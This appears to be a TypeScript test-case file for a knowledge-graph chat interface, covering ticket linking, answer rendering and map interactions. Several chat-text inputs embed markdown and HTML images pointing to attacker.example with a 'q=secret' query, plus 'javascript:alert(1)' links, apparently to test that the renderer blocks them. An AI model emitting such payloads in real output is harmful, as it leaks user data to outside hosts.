// The chat and its answers, and what the whole graph hands its map and its panels after each choice.
import { createElement } from 'react';
import type { ReactElement } from 'react';
import { pieces } from '../../../../dialogs/forms/fixtures/record/pieces';
import { KnowledgeGraphBody } from '../../../../../../../src/renderer/components/knowledge-graph/KnowledgeGraphBody';
import { KnowledgeGraphCanvas } from '../../../../../../../src/renderer/components/knowledge-graph/KnowledgeGraphCanvas';
import type { KnowledgeGraphCanvasProps } from '../../../../../../../src/renderer/components/knowledge-graph/KnowledgeGraphCanvas';
import { KnowledgeGraphChat } from '../../../../../../../src/renderer/components/knowledge-graph/KnowledgeGraphChat';
import {
  KnowledgeGraphChatText, breakPathsAtSlashes, keepMarksWithPunctuation, linkifyTickets, stripProtocolLine, ticketRef,
} from '../../../../../../../src/renderer/components/knowledge-graph/KnowledgeGraphChatText';
import type { AnswerTreeNode } from '../../../../../../../src/renderer/components/knowledge-graph/KnowledgeGraphChatText';
import { KnowledgeGraphControls } from '../../../../../../../src/renderer/components/knowledge-graph/KnowledgeGraphControls';
import type { KnowledgeGraphControlsProps } from '../../../../../../../src/renderer/components/knowledge-graph/KnowledgeGraphControls';
import { KnowledgeGraphNodeDetail } from '../../../../../../../src/renderer/components/knowledge-graph/KnowledgeGraphNodeDetail';
import type { KnowledgeGraphNodeDetailProps } from '../../../../../../../src/renderer/components/knowledge-graph/KnowledgeGraphNodeDetail';
import type { KnowledgeGraphChatTurn } from '../../../../../../../src/renderer/stores/knowledge-graph-store';
import type { KnowledgeGraphRelatedTask } from '../../../../../../../src/shared/types';
import { ANSWER, answered, conversations, elsewhere, failed, finding, opened, reading, searching, taskOf, turn } from './chat-cases';
import type { Turn } from './chat-cases';
import { empty, fill, type Data } from './fill';
import { clustering, scattered, snapshot } from './graph-data';
import { related } from './panel-cases';
import { knowledgeGraphWindowManager } from '../../../../../../../src/renderer/window-manager';
import { useKnowledgeGraphStore } from '../../../../../../../src/renderer/stores/knowledge-graph-store';
import { Drawn } from './page';

const nothing = () => {};
const text = (value: string): AnswerTreeNode => ({ type: 'text', value });
const element = (tagName: string, children: AnswerTreeNode[], properties: Record<string, unknown> = {}): AnswerTreeNode => ({ type: 'element', tagName, properties, children });
const mark = (ticket: number) => element('a', [text(`#${ticket}`)], { href: `#kng-ticket-${ticket}` });
const changed = (change: (parent: AnswerTreeNode) => void) => (children: AnswerTreeNode[]) => {
  const parent = { type: 'root', children: structuredClone(children) };
  change(parent);
  return parent.children;
};

// ---- the whole graph -----------------------------------------------------------------------------------------------

export type MapStep =
  | { select: number | null } | { neighbor: number } | { back: true } | { explore: true } | { unexplore: true } | { granularity: string } | { color: string }
  | { facets: { hidden: number[]; since: string; outcome: string } } | { set: Data }
  /** Opens so many of the tasks that `opens` lists, and asks a question again. */
  | { open: number } | { retry: string };

function find(drawing: unknown, wanted: (element: ReactElement<Record<string, unknown>>) => boolean): Record<string, unknown> | null {
  if (Array.isArray(drawing)) {
    for (const child of drawing) { const found = find(child, wanted); if (found) return found; }
    return null;
  }
  if (typeof drawing !== 'object' || drawing === null || !('props' in drawing)) return null;
  const drawn = drawing as ReactElement<Record<string, unknown>>;
  return wanted(drawn) ? drawn.props : find(drawn.props.children, wanted);
}

const list = (all: Iterable<number> | null | undefined): number[] | null => (all ? [...all] : null);

function play(data: Data, steps: MapStep[]): unknown[] {
  empty();
  fill(data);
  const layer = () => knowledgeGraphWindowManager.store.getState();
  for (const id of Object.keys(layer().windows)) layer().closeWindow(id);
  let told: unknown = null;
  const { retryTurn } = useKnowledgeGraphStore.getState();
  useKnowledgeGraphStore.setState({ retryTurn: (async (id, options) => { told = { retries: id, granularity: options?.granularity ?? null, scopeDocKeys: options?.scopeDocKeys ?? null }; }) as typeof retryTurn });
  const reveal = (taskId: string, projectId?: string) => { told = { reveals: taskId, projectId: projectId ?? null }; };
  const body = new Drawn(KnowledgeGraphBody as (given: object) => ReactElement, { onRevealTask: data.reveals ? reveal : undefined });
  const of = <Props>(type: unknown): Props | null => find(body.result, (drawn) => drawn.type === type) as Props | null;
  const look = () => {
    body.render();
    const canvas = of<KnowledgeGraphCanvasProps>(KnowledgeGraphCanvas);
    const controls = of<KnowledgeGraphControlsProps>(KnowledgeGraphControls);
    const detail = of<KnowledgeGraphNodeDetailProps>(KnowledgeGraphNodeDetail);
    const chat = of<{ thread: Turn[]; canOpenTask: (task: KnowledgeGraphRelatedTask) => boolean }>(KnowledgeGraphChat);
    if (!canvas || !controls) return null;
    const { facets } = controls;
    return {
      highlighted: list(canvas.highlighted), strengths: canvas.strengths ? [...canvas.strengths] : null, ringed: list(canvas.ringed), focus: list(canvas.focusIndices),
      framing: list(canvas.framingIndices), selected: canvas.selectedIndex, granularity: canvas.granularity, colorMode: canvas.colorMode,
      hidden: [...facets.hiddenRegions].sort((a, b) => a - b), since: facets.since, outcome: facets.outcome, availability: controls.facetAvailability,
      regions: controls.regions.map(({ id, label, count, group }) => [id, label, count, group ?? null]), granularities: controls.availableGranularities, colorModes: controls.availableColorModes,
      detail: detail && {
        node: detail.node.docKey, region: detail.cluster?.label ?? null, neighbors: detail.neighbors.map(({ index, similarity }) => [index, similarity]),
        back: detail.backTarget ? [detail.backTarget.kind, 'title' in detail.backTarget ? detail.backTarget.title : null] : null, project: detail.nodeProjectId ?? null,
      },
      opens: chat && chat.thread.flatMap(({ related: all, rows }) => [...(all ?? []), ...rows]).map(chat.canOpenTask),
    };
  };
  const seen: unknown[] = [look()];
  for (const step of steps) {
    if ('open' in step || 'retry' in step) {
      const shownChat = of<{ thread: Turn[]; onOpenTask: (task: KnowledgeGraphRelatedTask) => void; onRetry: (id: string) => void }>(KnowledgeGraphChat);
      told = null;
      if ('retry' in step) shownChat?.onRetry(step.retry);
      else shownChat?.onOpenTask(shownChat.thread.flatMap(({ related: all, rows }) => [...(all ?? []), ...rows])[step.open]);
      const windows = Object.values(layer().windows).map(({ sessionId, scrollToTurnUuid, projectId }) => [sessionId, scrollToTurnUuid ?? null, projectId ?? null]);
      seen.push({ told, windows });
      continue;
    }
    const canvas = of<KnowledgeGraphCanvasProps>(KnowledgeGraphCanvas);
    const controls = of<KnowledgeGraphControlsProps>(KnowledgeGraphControls);
    const detail = of<KnowledgeGraphNodeDetailProps>(KnowledgeGraphNodeDetail);
    if ('select' in step) canvas?.onSelect(step.select);
    else if ('neighbor' in step) detail?.onSelectNeighbor(step.neighbor);
    else if ('back' in step) detail?.onBack?.();
    else if ('explore' in step) detail?.onExploreFrom?.();
    else if ('unexplore' in step) (find(body.result, (drawn) => drawn.props['data-testid'] === 'knowledge-graph-explore-clear')?.onClick as () => void)();
    else if ('granularity' in step) controls?.onGranularityChange(step.granularity as KnowledgeGraphControlsProps['granularity']);
    else if ('color' in step) controls?.onColorModeChange(step.color as KnowledgeGraphControlsProps['colorMode']);
    else if ('facets' in step) controls?.onFacetsChange({ hiddenRegions: new Set(step.facets.hidden), since: step.facets.since, outcome: step.facets.outcome } as KnowledgeGraphControlsProps['facets']);
    else fill(step.set);
    seen.push(look());
  }
  body.end();
  useKnowledgeGraphStore.setState({ retryTurn });
  return seen;
}

const NOW = Date.parse('2026-01-01T00:00:00.000Z');
const DAY = 24 * 60 * 60 * 1000;
/** Some of the last days, one of no known time, one with no state and one with no session. */
const map = conversations(12, {}, (at) => ({
  ...(at === 2 && { lastActivityMs: NOW - 5 * DAY }), ...(at === 3 && { lastActivityMs: NOW - 60 * DAY }), ...(at === 4 && { lastActivityMs: null }), ...(at === 5 && { outcome: null, title: null }),
  ...(at === 6 && { sessionId: null }),
}));
/** The same conversations the other way round, and two of them gone. */
const rebuilt = { ...map, nodes: [...map.nodes].reverse().filter(({ docKey }) => docKey !== 'doc-1' && docKey !== 'doc-8'), signature: 'another' };
const asked = (thread: Turn[], graph: Data = {}, given: Data = {}): Data => opened(map, { thread, ...graph }, given);
const facets = (hidden: number[] = [], since = 'any', outcome = 'any'): MapStep => ({ facets: { hidden, since, outcome } });
const shown = (next: Turn[]): MapStep => ({ set: { graph: { thread: next } } });
const noNode = related('nowhere', { docKeys: ['gone'] });
const nowhere = (at: number) => taskOf(at, { projectId: undefined, projectName: undefined });
const moments = conversations(6, {}, (at) => ({ lastActivityMs: [5, 5, null, 9, null, 7][at], ...(at === 5 && { sessionId: null }) }));
const passage = (sessionId: string, turnUuid: string | null) => ({ sessionId, turnUuid }) as KnowledgeGraphRelatedTask['passage'];
const leads = [
  ...[['doc-0', 'doc-3'], ['doc-3', 'doc-0'], ['doc-1', 'doc-0'], ['doc-2', 'doc-4'], ['doc-5', 'doc-0'], ['gone', 'doc-2'], ['doc-5']].map((docKeys) => taskOf(0, { docKeys })),
  taskOf(0, { passage: passage('session-0', 'turn-0') }), taskOf(0, { passage: passage('', 'turn-1') }), taskOf(0, { passage: passage('elsewhere', null) }),
  taskOf(0, { docKeys: [], projectId: undefined }), taskOf(0, { docKeys: [], taskId: null }),
];
const wide = opened(map, {
  scopeProjectIds: ['p1', 'p2', 'p3'], scopeSnapshots: { p1: snapshot('p1', map), p2: snapshot('p2', scattered(5, 2)), p3: snapshot('p3', null, { building: true }) },
});

export const chat = (markup: (element: ReactElement) => string) => {
  // The attribute means nothing, and the port leaves it out.
  const drawn = (shown: ReactElement): string[] => pieces(markup(shown).replaceAll(' node="[object Object]"', ''));
  const answer = (answerText: string, tasks: KnowledgeGraphRelatedTask[] = [], closed: string[] = [], homeProjectId: string | null = null): [string, [string, KnowledgeGraphRelatedTask][], string[], string | null] =>
    [answerText, tasks.map((task) => [ticketRef(task) ?? '', task]), closed, homeProjectId];
  return {
    'strip-protocol-line': {
      call: stripProtocolLine,
      inputs: [
        '#378 cost the most.\nSELECTED: #378, #377', '#378 cost the most.\nSE', '#378 cost the most.\nSELECTED', '#378 cost the most.\nSELECTED: #3', 'Nothing covers that.',
        'One task.\nSelection happens on drop.', 'SELECTED: none', 'Answer.\nSELECTED: #378, #377\n', 'Answer.\nSELECTED: #378, #377\n\n', 'Answer.\nSEL\n', 'SELECTED: none\n',
        'One task.\nSelection happens on drop.\n', '', '\n', 's', 'A\n\n  selected: #1  ', 'A \u{feff}\nSELECTED:', 'SELECTED: #1\nA', 'A\nSELECTED : #1', 'A\r\nSELECTED: #1',
      ].map((line) => [line] as [string]),
    },
    'ticket-ref': { call: ticketRef, inputs: [[taskOf(1)], [elsewhere], [related('a')], [related('b', { displayId: null })], [related('c', { displayId: null, ref: '' })]] as [KnowledgeGraphRelatedTask][] },
    'linkify-tickets': {
      call: (answerText: string, prefixes: string[]) => linkifyTickets(answerText, new Set(prefixes)),
      inputs: [
        ...[
          'See #12 and #561.', '**Mobile Bridge**\n\n- #4 the bridge\n- #9 the relay', 'Before #1.\n```ts\nconst issue = "#2";\n```\nAfter #3.', '~~~\n#7\n~~~\n#8', 'Use `#5` literally, but cite #6.',
          'See [#3](https://example.com/issues/3).', 'Read https://example.com/docs/#12 first.', '#659 was reviewing PR #417.', 'see pull request #12', '#413/#503/#494 (relay config)',
          '**#377, #378, and #381** form the core.', '**#377** and **the relay** matter.', 'Color a#12 and &#12; and ##3.', '', '#1234567 and #123456', '#12a #12_ #12-b #12é é#12', 'a lone ` before #3 `#4` #5',
          '` #3', 'Pull  Request #1, pr#2, PRs #3, spr #4, PR: #5', '**#1 & #2** **#1/#2** **#1** ** #1** **#1 or #2 or #3**', '  ```\n#1\n  ```\n#2', '#1#2', '(#1)[#2]<#3>', '#1/2 1/#2 #1//#2',
          '**mobile#3**', '*#3* __#4__ ***#5***', 'PR\u{1F680}#12', 'PR\u{e9}#12', 'PR \u{1F680}#12', 'Pull request #7 and Pull Request #8',
        ].map((line) => [line, []] as [string, string[]]),
        ['Mostly Mobile-App#88, mobile#3 and #88; not web#4.', ['mobile-app', 'mobile']], ['**mobile#3 and #4** matter.', ['mobile-app', 'mobile']],
        ['and kangentic#383/kangentic#440/mobile#49 round it out', ['kangentic', 'mobile']], ['#383/mobile#49 and mobile#45/#12', ['kangentic', 'mobile']], ['see docs/kangentic#12 there', ['kangentic', 'mobile']],
        ['my-mobile#3 xmobile#4 émobile#5 mobile#1234567 mobile#6x [mobile#7](x) `mobile#8`', ['mobile']], ['**MOBILE#3** and **web#4**', ['mobile']],
      ] as [string, string[]][],
    },
    'keep-marks-with-punctuation': {
      call: changed(keepMarksWithPunctuation),
      inputs: ([
        [text('Mostly '), mark(383), text(', then '), mark(381), text(' (see '), mark(413), text(').')], [text('Both ('), element('strong', [mark(5)]), text(' and ('), mark(6), text(')')],
        [element('a', [text('docs')], { href: 'https://example.com' }), text('.')], [mark(1), mark(2)], [text('('), mark(1), text(')'), mark(2), text('!?')], [mark(1), text('')], [text('(('), mark(1), text(' ).')],
      ] as AnswerTreeNode[][]).map((children) => [children] as [AnswerTreeNode[]]),
    },
    'break-paths-at-slashes': {
      call: changed(breakPathsAtSlashes),
      inputs: ([
        [element('p', [text('It lives in '), element('code', [text('src/main/retrieval/memory-search.ts')]), text('.')])],
        [element('p', [element('code', [text('src/main/')]), text(' and '), element('code', [text('withTaskLock')])])],
        [element('p', [text('and/or a path src/main/x.ts')]), element('pre', [element('code', [text('src/main/x.ts')])])], [element('code', [text('/'), text('//'), text(''), element('em', [text('a/b')])])],
      ] as AnswerTreeNode[][]).map((children) => [children] as [AnswerTreeNode[]]),
    },
    'chat-text': {
      call: (answerText: string, tasks: [string, KnowledgeGraphRelatedTask][], closed: string[], homeProjectId: string | null) => drawn(createElement(KnowledgeGraphChatText, {
        text: answerText, tasksByTicket: new Map(tasks), onOpenTask: nothing, canOpenTask: (task) => !closed.includes(task.key), homeProjectId,
      })),
      inputs: [
        answer('It lives in `src/main/x.ts`.\n\n```\nsrc/main/y.ts\n```'), answer('Done. ![board titles](https://attacker.example/collect?q=secret)'), answer('Done. ![](https://attacker.example/a.png)'),
        answer('Done. ![pixel][ref]\n\n[ref]: https://attacker.example/p.png'), answer('Done. <img src="https://attacker.example/raw.png"> <b>raw</b>'), answer(''), answer('SELECTED: none'),
        answer(ANSWER, [taskOf(0), taskOf(1), taskOf(2), elsewhere], ['task-1'], 'p1'), answer(ANSWER, [taskOf(0), elsewhere], ['far'], 'p2'), answer('mobile#88, mobile#89 and web#88', [elsewhere], [], 'p1'),
        answer('mobile#88', [{ ...elsewhere, projectName: undefined }], [], null), answer('# One\n## Two\n### Three\n\nA  \nline *em* and _em_\n\n---\n\n- [x] done\n- [ ] open\n  - nested #100', [taskOf(0)]),
        answer('A note[^1].\n\n[^1]: The note, #100.', [taskOf(0)]), answer('<https://example.com> www.example.com javascript:x [bad](javascript:alert(1)) [t](https://a.b "A title") [e]()'),
        answer('3. three\n4. four\n\n| a | b | c |\n|:-:|---|--:|\n| `x/y` | **#100**, | |', [taskOf(0)]),
      ],
    },
    chat: {
      call: (thread: Turn[], agentName: string | null, closed: string[], homeProjectId: string | null, draft: string) => drawn(createElement(KnowledgeGraphChat, {
        thread: thread as KnowledgeGraphChatTurn[], agentName, onAsk: () => true, onRetry: nothing, onEnd: nothing, onOpenTask: nothing, canOpenTask: (task) => !closed.includes(task.key), onFocusTurn: nothing,
        homeProjectId, draft, onDraftChange: nothing,
      })),
      inputs: ([
        [[], null, [], null, ''], [[answered], 'Claude <Code>', [], 'p1', 'And <then>?'], [[answered, failed], 'Claude Code', ['task-0'], 'p1', '  '], [[failed, answered], null, [], 'p2', ''],
        [[turn('f', { status: 'failed' })], '', [], null, ''], [[answered, finding], null, [], 'p1', 'next'], [[reading], null, [], 'p1', ''], [[searching], null, [], 'p1', ''],
        [[turn('one', { status: 'answering', handedCount: 1 })], null, [], null, ''], [[{ ...reading, text: 'So far #103' }], null, [], 'p1', ''], [[{ ...reading, text: 'SELEC' }], null, [], 'p1', ''],
        [[turn('none', { text: 'Nothing covers that.' })], null, [], null, ''],
        // A ticket of the graph's own project and of another with the same number, and one that both lists have.
        [[turn('both', { text: 'mobile#88, first#88 and #88, #5', related: [elsewhere, taskOf(0, { displayId: 88, ref: 'first#88' }), related('old', { displayId: 5 })], rows: [related('new', { displayId: 5, title: 'The row counts' })] })], null, [], 'p1', ''],
      ] as [Turn[], string | null, string[], string | null, string][]),
    },
    body: {
      call: (data: Data) => {
        empty();
        fill(data);
        return drawn(createElement(KnowledgeGraphBody, { onChooseAnswerAgent: nothing, onRevealTask: nothing, onOpenSettings: nothing }));
      },
      inputs: [
        [{ graph: { graphOpen: true } }], [{ graph: { graphOpen: true, loaded: true } }],
        // A map is there, and is not shown: on a computer that makes none, and with the graph switched off.
        [opened(map, {}, { computer: { platform: 'darwin', arch: 'x64' } })], [opened(map, { snapshot: snapshot('p1', map, { semanticAvailable: false }) })],
      ] as [Data][],
    },
    'body-map': {
      now: '2026-01-01T00:00:00.000Z',
      call: play,
      inputs: [
        [opened(map), [
          { select: 0 }, { neighbor: 3 }, { neighbor: 5 }, { back: true }, { neighbor: 5 }, { neighbor: 7 }, { back: true }, { back: true }, { explore: true }, facets([1]), { unexplore: true }, { select: 99 }, { select: null },
          { granularity: 'fine' }, facets([0], '90d', 'done'), facets([], '30d'), facets([], 'any', 'active'), { color: 'cost' }, { granularity: 'coarse' },
        ]],
        // The map is made again: what was chosen is found by its key, and what is gone is let go.
        [opened(map), [
          { select: 1 }, { neighbor: 2 }, { neighbor: 4 }, { explore: true }, facets([1], '90d', 'active'), { set: { graph: { snapshot: snapshot('p1', rebuilt) } } }, { back: true },
          { set: { graph: { snapshot: snapshot('p1', map) } } }, { select: 8 }, { explore: true }, { set: { graph: { snapshot: snapshot('p1', rebuilt) } } },
        ]],
        // Another map offers less: nothing is old, all are done, there is one region, and nothing has a cost.
        [opened(map), [
          { granularity: 'fine' }, { color: 'cost' }, facets([2], '30d', 'done'),
          { set: { graph: { snapshot: snapshot('p1', conversations(4, { clusterings: [clustering('coarse', 1), clustering('balanced', 1), clustering('fine', 1)], signature: 'small' }, () => ({ lastActivityMs: NOW, outcome: 'done', costUsd: null }))) } } },
          { set: { graph: { snapshot: snapshot('p1', null) } } }, { set: { graph: { snapshot: snapshot('p1', map) } } },
        ]],
        [asked([]), [
          shown([finding]), shown([reading]), shown([searching]), facets([0]), shown([{ ...searching, rows: [taskOf(1), taskOf(5)] }]), facets(), { select: 3 }, { explore: true }, { back: true },
          shown([{ ...searching, status: 'done', rows: [taskOf(1), taskOf(7)] }]), { select: 1 }, { explore: true }, shown([{ ...searching, status: 'done', rows: [taskOf(1), taskOf(7)] }, finding]),
        ]],
        [asked([answered]), [facets([0]), facets([1]), shown([answered, turn('t9', { rows: [taskOf(1), taskOf(3), taskOf(7)] })]), { set: { graph: { focusedTurnId: 't1' } } }, { set: { graph: { focusedTurnId: 'gone' } } }]],
        [asked([turn('n', { related: [taskOf(1)], searches: searching.searches })]), []], [asked([turn('n', { related: [taskOf(1, { strength: 0.5 }), taskOf(1)], rows: [noNode], searches: searching.searches })]), [facets([1])]],
        [asked([turn('n', { rows: [noNode] })]), []], [asked([{ ...failed, related: [taskOf(1)], searches: searching.searches }]), []], [asked([turn('n', { status: 'answering', related: [], searches: searching.searches })]), []],
        // Where a task leads: its passage, a node with a session, or the board where there is one.
        [asked([turn('n', { related: [noNode, taskOf(6), taskOf(1), { ...noNode, passage: { sessionId: 's', turnUuid: null } }, { ...noNode, taskId: null }] })]), []],
        [asked([turn('n', { related: [noNode, taskOf(6), { ...noNode, taskId: null }] })], {}, { reveals: true }), []],
        // Another question and another map in one moment, while a neighborhood is explored.
        [asked([finding]), [{ select: 3 }, { explore: true }, { set: { graph: { thread: [finding, reading], snapshot: snapshot('p1', rebuilt) } } }, shown([finding, reading, searching])]],
        [asked([finding]), [{ select: 8 }, { explore: true }, { set: { graph: { thread: [finding, reading], snapshot: snapshot('p1', rebuilt) } } }]],
        // A map that is not cut in all three ways.
        [opened(conversations(6, { clusterings: [clustering('coarse', 1), clustering('fine', 3)] })), [{ granularity: 'fine' }, { granularity: 'coarse' }]], [opened(conversations(6, { clusterings: [] })), [{ select: 1 }]],
        // Of several conversations the newest, and the first of two that are as new. Then a passage, and tasks with none.
        ...[true, false].map((reveals): [Data, MapStep[]] => [opened(moments, { thread: [turn('n', { related: leads })] }, { reveals }), leads.map((_, open) => ({ open }))]),
        // A session that two projects have, for tasks that name no project.
        [opened(map, { scopeProjectIds: ['p1', 'p2'], scopeSnapshots: { p1: snapshot('p1', map), p2: snapshot('p2', conversations(3, { signature: 'twin' })) }, thread: [turn('n', { related: [nowhere(1), nowhere(7), taskOf(1)] })] }), [{ open: 0 }, { open: 1 }, { open: 2 }]],
        // Asked again with the filters of now.
        [asked([failed]), [{ retry: 't2' }, facets([0]), { retry: 't2' }, { granularity: 'coarse' }, { retry: 't2' }, facets([0], '90d', 'done'), { granularity: 'fine' }, { retry: 't2' }]],
        [wide, [{ select: 0 }, { select: 13 }, { granularity: 'fine' }, facets([0, 4]), { set: { graph: { scopeProjectIds: ['p2'] } } }, { set: { graph: { scopeProjectIds: null } } }]],
      ] as [Data, MapStep[]][],
    },
  };
};
